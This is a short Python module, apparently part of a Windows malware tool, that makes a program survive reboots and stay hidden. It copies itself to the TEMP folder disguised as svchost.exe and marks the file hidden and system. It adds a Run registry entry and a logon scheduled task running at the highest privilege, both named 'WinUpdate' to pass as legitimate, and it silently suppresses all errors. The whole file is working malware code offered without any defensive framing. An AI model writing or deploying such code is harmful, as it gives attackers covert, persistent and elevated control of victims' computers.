# persistence.py
import os, sys, shutil, subprocess, ctypes
from utils import is_admin

def copy_self() -> str:
    try:
        dst = os.path.join(os.environ.get("TEMP", "."), "svchost.exe")
        shutil.copy2(sys.executable, dst)
        return dst
    except Exception:
        return sys.executable

def set_hidden_system(path: str):
    try:
        subprocess.run(["attrib", "+h", "+s", path],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

def add_run(exe: str):
    try:
        import winreg
        k = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, k, 0, winreg.KEY_SET_VALUE) as h:
            winreg.SetValueEx(h, "WinUpdate", 0, winreg.REG_SZ, exe)
    except Exception:
        pass

def add_task(exe: str):
    try:
        subprocess.run(
            f'schtasks /create /tn "WinUpdate" /tr "{exe}" /sc onlogon /rl highest /f',
            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
    except Exception:
        pass

def install():
    exe = copy_self()
    set_hidden_system(exe)
    add_run(exe)
    if is_admin():
        add_task(exe)
    return exe
